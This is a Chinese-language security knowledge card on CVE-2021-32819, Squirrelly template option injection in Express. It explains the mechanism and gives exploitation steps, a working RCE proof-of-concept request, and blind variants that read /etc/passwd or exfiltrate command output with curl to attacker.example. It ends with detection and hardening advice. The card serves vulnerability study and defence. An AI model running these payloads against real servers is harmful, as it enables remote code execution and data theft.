---
id: web-nodejs-ssti-squirrelly-defaultfilter-code-injection
title: Squirrelly defaultFilter 选项可控导致模板编译代码注入（CVE-2021-32819）
type: scenario
domain: web
path: web/nodejs/ssti
technique: squirrelly-defaultfilter-code-injection
aliases:
- CVE-2021-32819
- Squirrelly RCE
- defaultFilter 注入
- 模板引擎选项注入
tags:
- nodejs
- express
- ssti
- squirrelly
- cve-2021-32819
- code-injection
- rce
cve:
- CVE-2021-32819
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V804
  verified_at: '2026-11-15T06:10:03+08:00'
  notes: 已对照原文全文与 7 张图片核对：server.js res.render('index.squirrelly', req.query)、模板 {{it.variable}}、payload defaultFilter=e')); let require = global.require || global.process.mainModule.constructor._load; require('child_process').exec('dir'); // 均一致，卡片仅将 dir 改为 id 作为通用示例。CVE-2021-32819 编号与原文一致；原文未写受影响版本区间，故未设 affected_versions（卡片已注明以官方公告为准）。未验证点：未安装 Squirrelly 复跑渲染注入；未联网核对官方 CVE 版本区间；frontmatter 无 sources/source_url。
---

## 一句话结论

当 Express 应用把 `req.query` 直接作为 `res.render` 的选项/数据传给 Squirrelly 时，攻击者可以用 `?defaultFilter=` 控制 `defaultFilter` 选项；存在 CVE-2021-32819 的版本会把该字符串拼进模板编译生成的函数代码，攻击者闭合语句后注入 `require('child_process').exec(...)`，在渲染阶段执行任意命令。

## 原理

- Squirrelly 的 `defaultFilter` 本应是过滤器函数引用，用于对模板输出做默认处理。存在缺陷的版本没有校验该选项的类型和内容，把它当作代码片段拼进编译生成的函数体。
- Express 模板渲染时，`res.render(view, data)` 的第二个参数既是模板 locals，也是传给模板引擎的选项；应用设置 `app.set('view engine', 'squirrelly')` 后，`req.query` 中名为 `defaultFilter` 的键会作为引擎选项进入 Squirrelly。
- 攻击者提交形如 `e')); <任意 JS> //` 的值：`e'));` 闭合编译代码中的字符串与函数调用，`//` 注释掉剩余代码，注入的 JS 在模板编译/渲染阶段执行。示例中的模板 `{{it.variable}}` 只负责触发渲染，payload 不依赖模板内容。
- 执行发生在 Node 主进程的模块作用域，可用 `global.require` 或 `global.process.mainModule.constructor._load` 加载 child_process 执行系统命令。
- 为什么成立：模板引擎选项属于“编译器配置”而不是“模板数据”，却来自与模板数据相同的请求对象；一旦选项被用户控制，其值就会被拼进生成代码，等同于代码注入。

## 触发条件

- 使用存在 CVE-2021-32819 的 Squirrelly 版本（版本区间以官方公告为准，原文未标注）。
- 应用把用户可控数据传入模板引擎选项，典型写法是 `res.render('index.squirrelly', req.query)` 或把请求体合并进 render 选项。
- 攻击者能访问会触发该模板渲染的路由；服务端进程可加载 child_process。

## 利用步骤

1. 识别模板引擎为 Squirrelly（结合源码、模板后缀、渲染报错栈判断）。
2. 确认请求数据进入 render 选项而非仅作为 locals：尝试 `?defaultFilter=xxx` 观察渲染行为/报错变化。
3. 发送闭合字符串并注入命令执行的 payload，用注释符截断模板编译器生成的剩余代码。
4. 用回显、写文件或 DNS/HTTP 外带验证命令执行；随后可反弹 shell 或读取配置/密钥。

## PoC

```http
GET /?defaultFilter=e'));%20let%20require%20=%20global.require%20||%20global.process.mainModule.constructor._load;%20require('child_process').exec('id');%20// HTTP/1.1
Host: target
```

```text
# 盲打变体：把 exec('id') 换成 execSync('cat /etc/passwd > /www/static/out.txt')
# 或 execSync('curl http://attacker.example/$(id)')
```

## 变体与关联

- 变体：同类“渲染选项注入”模式还有 EJS 的 `outputFunctionName`/`escapeFunction`、Handlebars 的 AST 对象注入；共性都是用户数据进入引擎编译选项而不是模板数据。
- 变体：若 `defaultFilter` 被应用过滤，可尝试其他可拼进生成代码的选项键，或先用原型污染把选项写入 `Object.prototype`。
- 关联：[[web-nodejs-ssti-ejs-cve-2022-29078-settings-view-options-rce]]（Express 把 req.query 作为 render data 导致 EJS 选项注入）、[[web-nodejs-ssti-handlebars-ast-injection]]（AST 对象注入）、[[web-nodejs-prototype-pollution-ejs-outputfunctionname-rce]]（原型污染写模板选项）。
- 边界：若应用只把请求数据当 locals、不传给引擎选项，或已升级到修复版本，此链失效；原文未给出受影响版本区间，卡片不填写 affected_versions。

## 检测与防御

- 防御：升级 Squirrelly 到修复版本；不要把 `req.query`/`req.body` 原样作为 render 选项，明确区分“模板数据”和“引擎配置”。
- 防御：对模板引擎选项做白名单，只允许应用显式设置的安全键；`defaultFilter` 必须是代码中传入的函数引用，禁止来自请求。
- 检测：请求中出现 `defaultFilter`、`outputFunctionName`、`escapeFunction`、`settings[view options]` 等引擎选项键；模板渲染报错栈出现编译函数异常；Node 进程出现异常子进程或外连。
